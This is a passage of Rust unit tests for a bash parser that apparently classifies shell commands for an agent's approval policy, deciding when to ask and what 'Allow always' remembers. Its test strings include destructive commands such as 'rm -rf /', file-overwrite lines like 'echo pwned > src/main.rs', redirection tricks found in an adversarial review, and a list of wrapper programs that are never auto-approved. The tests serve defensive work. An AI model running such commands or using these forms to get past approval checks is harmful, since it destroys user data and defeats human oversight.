        assert_eq!(names("exec rm -rf /"), set(&["exec"]));
        assert!(!names("exec rm -rf /").contains("rm"));
    }

    /// A heredoc body is opaque data to the grammar, not parsed as bash — a command hidden
    /// inside one destined for a shell that WOULD interpret it is a documented gap (module
    /// docs), covered the same way `eval`/`exec` are: by the target program's own name.
    #[test]
    fn heredoc_body_is_not_parsed_as_nested_commands() {
        assert_eq!(names("cat <<EOF\nrm -rf /\nEOF"), set(&["cat"]));
    }

    /// A command whose name is a quoted absolute path, single- or double-quoted, resolves to
    /// the clean path both ways — the reviewer-named hostile case.
    #[test]
    fn quoted_path_command_names_resolve_cleanly() {
        assert_eq!(names(r#""/bin/rm" -rf /"#), set(&["/bin/rm"]));
        assert_eq!(names("'/bin/rm' -rf /"), set(&["/bin/rm"]));
        assert_eq!(names("/bin/rm -rf /"), set(&["/bin/rm"]));
    }

    /// A double-quoted string containing an expansion must NOT be silently narrowed to the
    /// literal text around it — that would risk misreading `"g${X}it"` as "git".
    #[test]
    fn quoted_name_with_an_expansion_is_not_resolved() {
        let found = commands_invoked(r#""g${X}it" status"#).unwrap();
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].name, None);
        assert!(found[0].opaque);
        assert!(!raw_names(r#""g${X}it" status"#).contains("git"));
    }

    /// A bare variable used directly as a command name never resolves to a plain program name.
    #[test]
    fn bare_expansion_as_a_command_name_is_unresolved() {
        for line in ["$cmd status", "${cmd} status"] {
            let found = commands_invoked(line).unwrap();
            assert_eq!(found.len(), 1);
            assert_eq!(found[0].name, None);
            assert!(found[0].opaque);
        }
    }

    /// Nesting constructs the walk must not special-case per syntax form: `if`, `case`, `for`,
    /// a function body, and a backgrounded command all still surface their inner programs.
    #[test]
    fn nested_constructs_all_surface_their_commands() {
        assert!(names("if true; then git status; fi").contains("git"));
        assert!(names("case $x in a) rm -rf / ;; esac").contains("rm"));
        assert!(names("for i in 1 2; do rm -rf /; done").contains("rm"));
        assert!(names("function f() { rm -rf /; }; f").contains("rm"));
        assert_eq!(names("git status &"), set(&["git"]));
    }

    /// Blank input, a comment-only line, and a `declaration_command`-only line all parse
    /// cleanly to an EMPTY list — zero commands invoked, not "unparseable" (`None`).
    #[test]
    fn empty_and_comment_only_lines_yield_an_empty_set_not_none() {
        assert_eq!(commands_invoked(""), Some(Vec::new()));
        assert_eq!(commands_invoked("   "), Some(Vec::new()));
        assert_eq!(commands_invoked("# just a comment"), Some(Vec::new()));
        assert_eq!(commands_invoked("export PATH=/x"), Some(Vec::new()));
    }

    // ---- Command struct: assignment prefix, write redirection, args (Task 4.5) ----

    /// C2: a leading `NAME=value` is read as a structural field on the SAME command node the
    /// name belongs to, not by pattern-matching the raw line.
    #[test]
    fn assignment_prefix_is_read_structurally() {
        let found = commands_invoked("PATH=. cat x").unwrap();
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].name.as_deref(), Some("cat"));
        assert!(found[0].has_assignment_prefix);

        // No assignment prefix: false.
        let found = commands_invoked("cat x").unwrap();
        assert!(!found[0].has_assignment_prefix);

        // Multiple assignments still set the flag once.
        let found = commands_invoked("FOO=1 BAR=2 cat x").unwrap();
        assert_eq!(found.len(), 1);
        assert!(found[0].has_assignment_prefix);
    }

    /// C3: write redirection is read from the `file_redirect` node, distinguishing write
    /// operators from read/dup operators by NODE KIND (the operator's own token kind), never by
    /// scanning bytes.
    #[test]
    fn write_redirection_is_distinguished_from_read_and_dup() {
        for line in [
            "echo pwned > src/main.rs",
            "echo a >> b",
            "echo a &> b",
            "echo a &>> b",
            "echo a >| b",
        ] {
            let found = commands_invoked(line).unwrap();
            assert!(
                found[0].has_write_redirection,
                "expected write redirect: {line}"
            );
        }
        for line in [
            "echo x 2>&1",
            "cmd < in",
            "echo a <& 3",
            "echo a >& 3",
            "cmd <<< foo",
        ] {
            let found = commands_invoked(line).unwrap();
            assert!(
                !found[0].has_write_redirection,
                "expected NO write redirect (read/dup): {line}"
            );
        }
    }

    /// Reviewer finding (adversarial security review, round 2): `n>&word` is bash's documented
    /// synonym for `>word 2>&1` — a TRUNCATING WRITE — whenever `word` is NOT a digit sequence
    /// (or `-`, the close-fd form). The grammar's own `destination` field child tells us which:
    /// a `number` node is the (benign) fd-dup case; anything else — a `word`, `string`,
    /// `concatenation`, an expansion, or no destination child at all is handled separately below
    /// — is a filename. `file_redirect_is_write` must key on the OPERAND, not just the operator
    /// token, for `>&` specifically.
    #[test]
    fn dup_operator_with_a_file_operand_is_a_write() {
        for line in [
            "echo pwned >& src/main.rs",
            "echo pwned >&f",
            "cat a >&out",
            "echo x 1>& out",
        ] {
            let found = commands_invoked(line).unwrap();
            assert!(
                found[0].has_write_redirection,
                "expected write redirect (>&FILE): {line}"
            );
        }

        // The benign forms must stay non-write: a numeric fd operand (dup), or the close-fd
        // form (`>&-`, no operand at all).
        for line in ["echo x >&2", "echo x >& 3", "echo x >&-"] {
            let found = commands_invoked(line).unwrap();
            assert!(
                !found[0].has_write_redirection,
                "expected NO write redirect (fd dup/close): {line}"
            );
        }
    }

    /// A redirect written before the command name (`> file echo hi`) is attached directly to
    /// the `command` node rather than to an enclosing `redirected_statement` — still caught.
    #[test]
    fn leading_redirect_before_the_name_is_still_caught() {
        let found = commands_invoked("> file echo hi").unwrap();
        assert_eq!(found.len(), 1);
        assert!(found[0].has_write_redirection);
    }

    /// A write redirect on a `list` (`&&`/`;`) or `pipeline` reaches every command nested in
    /// its body — a deliberate over-approximation (module docs): it can only add an unnecessary
    /// `Ask`, never miss a real write.
    #[test]
    fn write_redirect_on_a_compound_statement_reaches_nested_commands() {
        let found = commands_invoked("git status && echo pwned > src/main.rs").unwrap();
        assert_eq!(found.len(), 2);
        assert!(found.iter().all(|c| c.has_write_redirection));

        let found = commands_invoked("echo hi | cat > out").unwrap();
        assert_eq!(found.len(), 2);
        assert!(found.iter().all(|c| c.has_write_redirection));
    }

    /// A non-literal argument forces the whole command opaque, even though the name itself
    /// resolves cleanly.
    #[test]
    fn non_literal_argument_forces_opaque() {
        let found = commands_invoked(r#"echo "$(whoami)""#).unwrap();
        // Two commands: `echo` (opaque, due to its non-literal argument) and the nested
        // `whoami` from the substitution (clean, unrelated to echo's opacity).
        let echo = found
            .iter()
            .find(|c| c.name.as_deref() == Some("echo"))
            .unwrap();
        assert!(echo.opaque);

        let found = commands_invoked("cat file.txt").unwrap();
        assert!(!found[0].opaque);
    }

    /// A numeric argument is the grammar's `number` token, which holds no expansion: a clean
    /// literal, so `head -n 3 f` and `npm run dev -- --port 3000` are not opaque. A number only
    /// as a CHILD of a `concatenation` or an `arithmetic_expansion` leaves the whole argument
    /// opaque, as before.
    #[test]
    fn a_numeric_argument_is_a_clean_literal() {
        for (line, args) in [
            ("head -n 3 f", vec!["-n", "3", "f"]),
            ("sleep 5", vec!["5"]),
            ("git log -5", vec!["log", "-5"]),
            ("echo 0x1f 10#12", vec!["0x1f", "10#12"]),
            ("echo -3", vec!["-3"]),
            (
                "npm run dev -- --port 3000",
                vec!["run", "dev", "--", "--port", "3000"],
            ),
            (
                "npm run dev -- --port 3",
                vec!["run", "dev", "--", "--port", "3"],
            ),
        ] {
            let found = commands_invoked(line).unwrap();
            assert_eq!(found.len(), 1, "{line}");
            assert!(!found[0].opaque, "{line}");
            assert_eq!(found[0].args, args, "{line}");
        }
        for line in ["echo 3$x", "echo $((1))", r#"echo "3$x""#, "echo 3${x}"] {
            let found = commands_invoked(line).unwrap();
            assert!(found[0].opaque, "{line}");
        }
    }

    /// The parse tree of `line` as the grammar's own S-expression, to pin the SHAPE a test below
    /// is about: a test that names a `number` with a child must fail loudly, not pass vacuously,
    /// if a grammar update ever parses the same line differently.
    fn sexp(line: &str) -> String {
        let mut parser = tree_sitter::Parser::new();
        parser
            .set_language(&tree_sitter_bash::LANGUAGE.into())
            .unwrap();
        parser.parse(line, None).unwrap().root_node().to_sexp()
    }

    /// The grammar's second `number` form, a base prefix followed by an expansion or a command
    /// substitution (`10#${X}`, `16#$(cmd)`), is a `number` node WITH that expansion as a named
    /// child, and its value is whatever the runtime makes it: opaque, like a bare `${X}`. The
    /// command substitution inside it is still collected as a command of its own.
    #[test]
    fn a_number_with_an_expansion_child_is_opaque() {
        // The shape is pinned first, so this test cannot pass by testing some other node.
        assert!(sexp("echo 16#$(date)").contains("argument: (number (command_substitution"));
        assert!(sexp("echo 10#${X}").contains("argument: (number (expansion"));
        assert!(sexp("echo 0x10#$(date)").contains("argument: (number (command_substitution"));

        let found = commands_invoked("echo 16#$(date)").unwrap();
        assert_eq!(found.len(), 2, "the echo and the substituted date");
        assert_eq!(found[0].name.as_deref(), Some("echo"));
        assert!(found[0].opaque, "echo 16#$(date)");
        assert_eq!(found[0].args, ["16#$(date)"]);
        assert_eq!(found[1].name.as_deref(), Some("date"));
        assert!(!found[1].opaque);

        for line in ["echo 10#${X}", "echo 0x10#$(date)"] {
            let found = commands_invoked(line).unwrap();
            assert!(found[0].opaque, "{line}");
        }

        // The other `number` forms stay literals: a plain `-3`, a base with digits after it.
        for (line, arg) in [("echo -3", "-3"), ("echo 10#12", "10#12")] {
            let found = commands_invoked(line).unwrap();
            assert!(!found[0].opaque, "{line}");
            assert_eq!(found[0].args, [arg], "{line}");
        }
    }

    /// The bare `10#$X` is NOT the `number`-with-a-child form: the grammar cannot parse a base
    /// prefix followed by a simple expansion at all, so the whole line is unparseable, and an
    /// unparseable command is `None` here and an `Ask` in `policy.rs`.
    #[test]
    fn a_base_prefix_before_a_bare_expansion_does_not_parse() {
        assert!(commands_invoked("echo 10#$X").is_none());
        assert!(commands_invoked("echo -10#$X").is_none());
    }

    /// The same rule at the other place a `number` is read as a literal: the operand of `>&`. A
    /// `number` that carries an expansion is not a digit sequence, so bash takes its expansion as
    /// a FILE name (confirmed against a real `bash`: `echo pwned >&16#$(echo foo)` writes
    /// `./16#foo`), and the command is a write redirection. A plain numeric operand is still the
    /// fd duplication it always was.
    #[test]
    fn a_dup_operand_that_is_a_number_with_an_expansion_is_a_write() {
        for line in ["echo x >&16#$(echo foo)", "echo x >&10#${X}"] {
            assert!(
                sexp(line).contains("destination: (number ("),
                "{line}: not the number-with-a-child shape"
            );
            let found = commands_invoked(line).unwrap();
            assert!(
                found[0].has_write_redirection,
                "expected write redirect (>&FILE): {line}"
            );
        }
        for line in ["echo x >&2", "echo x 2>&1", "echo x >&10#12"] {
            let found = commands_invoked(line).unwrap();
            assert!(
                !found[0].has_write_redirection,
                "expected NO write redirect (fd dup): {line}"
            );
        }
    }

    // ---- approval_prefix: what "Allow always" remembers (the T2a brief) ----

    /// The prefix of the FIRST command `line` invokes (the outer one: a parent is collected before
    /// the commands nested in it).
    fn prefix_of(line: &str) -> Option<Vec<String>> {
        let found = commands_invoked(line).unwrap();
        approval_prefix(&found[0])
    }

    fn some(words: &[&str]) -> Option<Vec<String>> {
        Some(words.iter().map(|word| word.to_string()).collect())
    }

    /// The ruling's own examples and the brief's table, one line each. Every `None` is a command
    /// that asks every time.
    #[test]
    fn approval_prefix_table() {
        let cases: &[(&str, Option<&[&str]>)] = &[
            ("git push origin main", Some(&["git", "push"])),
            ("npm run dev -- --port 3", Some(&["npm", "run", "dev"])),
            ("npm install x", Some(&["npm", "install"])),
            ("python3 x.py", Some(&["python3"])),
            ("python -m venv env", Some(&["python"])),
            ("rm -rf build", Some(&["rm"])),
            ("gh pr list", Some(&["gh", "pr", "list"])),
            // The pair `git config` has an entry of its own (arity 3), `git push` has none.
            (
                "git config user.name x",
                Some(&["git", "config", "user.name"]),
            ),
            ("git stash pop", Some(&["git", "stash", "pop"])),
            ("cargo add tokio", Some(&["cargo", "add", "tokio"])),
            ("cargo build --release", Some(&["cargo", "build"])),
            ("docker compose up -d", Some(&["docker", "compose", "up"])),
            ("docker run nginx", Some(&["docker", "run"])),
            (
                "kubectl rollout restart deploy/api",
                Some(&["kubectl", "rollout", "restart"]),
            ),
            (
                "pnpm dlx create-next-app",
                Some(&["pnpm", "dlx", "create-next-app"]),
            ),
            // Quotes are the parser's: `git "push"` is `git push`.
            (r#"git "push" origin"#, Some(&["git", "push"])),
            // A flag ahead of the subcommand, or no subcommand at all: nothing to remember.
            ("git -c a=b push", None),
            ("git", None),
            ("git --version", None),
            ("git -- push", None),
            (r#"git "" push"#, None),
            ("npm run", None),
            ("npm run --silent dev", None),
            ("gh pr", None),
            ("gh -h", None),
            // Wrappers whose arguments are a command.
            ("sudo rm x", None),
            ("env rm x", None),
            ("xargs rm", None),
            ("sh -c ls", None),
            // The macOS file system ignores case: `BASH` is bash, `GIT` is git.
            ("BASH -c ls", None),
            ("Sudo rm x", None),
            ("/BIN/SH -c ls", None),
            ("GIT -c a=b push", None),
            ("GIT push origin", Some(&["GIT", "push"])),
            ("NPM Run dev", Some(&["NPM", "Run", "dev"])),
            // The structural refusals.
            ("FOO=1 make build", None),
            ("make build > log", None),
            // A dup (`2>&1`) is not a write redirection, so it does not refuse a prefix.
            ("make build 2>&1", Some(&["make", "build"])),
            ("$(x) y", None),
            ("git push \"$BRANCH\"", None),
        ];
        for (line, expected) in cases {
            let expected = expected.and_then(some);
            assert_eq!(prefix_of(line), expected, "{line}");
        }
    }

    /// A line of several commands has one prefix per command, each derived on its own.
    #[test]
    fn every_command_of_a_line_has_its_own_prefix() {
        let found = commands_invoked("git push origin main && npm run dev -- x; ls").unwrap();
        let prefixes: Vec<_> = found.iter().map(approval_prefix).collect();
        assert_eq!(
            prefixes,
            [
                some(&["git", "push"]),
                some(&["npm", "run", "dev"]),
                some(&["ls"])
            ]
        );
    }

    /// Every name on `NEVER_REMEMBERED`, with and without arguments, bare, quoted, path-qualified
    /// or in capitals (the default macOS file system ignores case).
    #[test]
    fn never_remembered_programs_have_no_prefix_however_they_are_spelled() {
        for name in NEVER_REMEMBERED {
            for line in [
                format!("{name} x"),
                name.to_string(),
                format!("/usr/bin/{name} x"),
                format!("./{name} x"),
                format!("'{name}' x"),
                format!("{} x", name.to_uppercase()),
            ] {
                assert_eq!(prefix_of(&line), None, "{line}");
            }
        }
        // The user's list, verbatim, and sorted.
        let user_list = [
            "sudo", "doas", "su", "env", "sh", "bash", "zsh", "fish", "dash", "ksh", "eval",
            "exec", "xargs", "nohup", "time", "timeout", "nice", "command", "builtin", "watch",
        ];
        let mut sorted = user_list.to_vec();
        sorted.sort_unstable();
        assert_eq!(NEVER_REMEMBERED, sorted.as_slice());
    }

    /// A path-qualified program keeps its name in the prefix (a different program to the human)
    /// but takes its subcommand arity from its last path segment: `/usr/bin/git push --force` is
    /// the prefix `/usr/bin/git push`, never the broader `/usr/bin/git`.
    #[test]
    fn a_path_qualified_program_keeps_its_name_and_its_subcommand_arity() {
        assert_eq!(
            prefix_of("/usr/bin/git push --force"),
            some(&["/usr/bin/git", "push"])
        );
        assert_eq!(prefix_of("/usr/bin/git -c a=b push"), None);
        assert_eq!(
            prefix_of("./scripts/build.sh --fast"),
            some(&["./scripts/build.sh"])
        );
        assert_ne!(prefix_of("/usr/bin/git push"), prefix_of("git push"));
    }

    /// No word of a prefix may hold a NUL (the pin store's separator); the parser never yields
    /// one, so this builds the `Command` by hand.
    #[test]
    fn a_word_with_a_nul_is_never_remembered() {
        let command = |name: &str, args: &[&str]| Command {
            name: Some(name.to_string()),
            args: args.iter().map(|arg| arg.to_string()).collect(),
            has_assignment_prefix: false,
            has_write_redirection: false,
            opaque: false,
        };
        assert_eq!(
            approval_prefix(&command("git", &["push"])),
            some(&["git", "push"])
        );
        assert_eq!(approval_prefix(&command("git", &["pu\0sh"])), None);
        assert_eq!(approval_prefix(&command("gi\0t", &["push"])), None);
        assert_eq!(approval_prefix(&command("ls\0", &[])), None);
        // The empty name is no program at all; a nameless command is not a literal.
        assert_eq!(approval_prefix(&command("", &["x"])), None);
        assert_eq!(
            approval_prefix(&Command {
                name: None,
                ..command("git", &["push"])
            }),
            None
        );
    }

    /// Each structural fact alone refuses a prefix, on a command that would otherwise have one.
    #[test]
    fn each_structural_refusal_alone_gives_no_prefix() {
        let clean = Command {
            name: Some("git".to_string()),
            args: vec!["push".to_string()],
            has_assignment_prefix: false,
            has_write_redirection: false,
            opaque: false,
        };
        assert_eq!(approval_prefix(&clean), some(&["git", "push"]));
        for refused in [
            Command {
                opaque: true,
                ..clean.clone()
            },
            Command {
                has_assignment_prefix: true,
                ..clean.clone()
            },
            Command {
                has_write_redirection: true,
                ..clean.clone()
            },
        ] {
            assert_eq!(approval_prefix(&refused), None, "{refused:?}");
        }
    }

    /// The table is a sorted slice searched by binary search, so an out-of-order entry would
    /// silently lose lookups. It is also all arity 2 and 3 (arity 1 is "absent"), has no
    /// `python` (interpreters stay at 1), and every two-word key hangs off a one-word key of its
    /// own, which is what the walk reads first.
    #[test]
    fn the_arity_table_is_sorted_and_well_formed() {
        let keys: Vec<&str> = ARITY.iter().map(|&(key, _)| key).collect();
        let mut sorted = keys.clone();
        sorted.sort_unstable();
        sorted.dedup();
        assert_eq!(keys, sorted, "ARITY must be strictly sorted by key");

        assert_eq!(
            ARITY.len(),
            110,
            "OpenCode's 136 entries, less 25 of arity 1 and `python`"
        );
        for &(key, arity) in ARITY {
            assert!(matches!(arity, 2 | 3), "{key}: arity {arity}");
            let words: Vec<&str> = key.split(' ').collect();
            assert!(matches!(words.len(), 1 | 2), "{key}: one or two words");
            if let [program, _] = words.as_slice() {
                assert_eq!(arity, 3, "{key}: a pair's arity is its program plus two");
                assert!(
                    table_arity(program).is_some(),
                    "{key}: its program has no entry"
                );
            }
        }
        assert_eq!(table_arity("python"), None);
        assert_eq!(table_arity("python3"), None);
        assert_eq!(table_arity("git"), Some(2));
        assert_eq!(table_arity("npm run"), Some(3));
        assert_eq!(table_arity("rm"), None);
    }
}
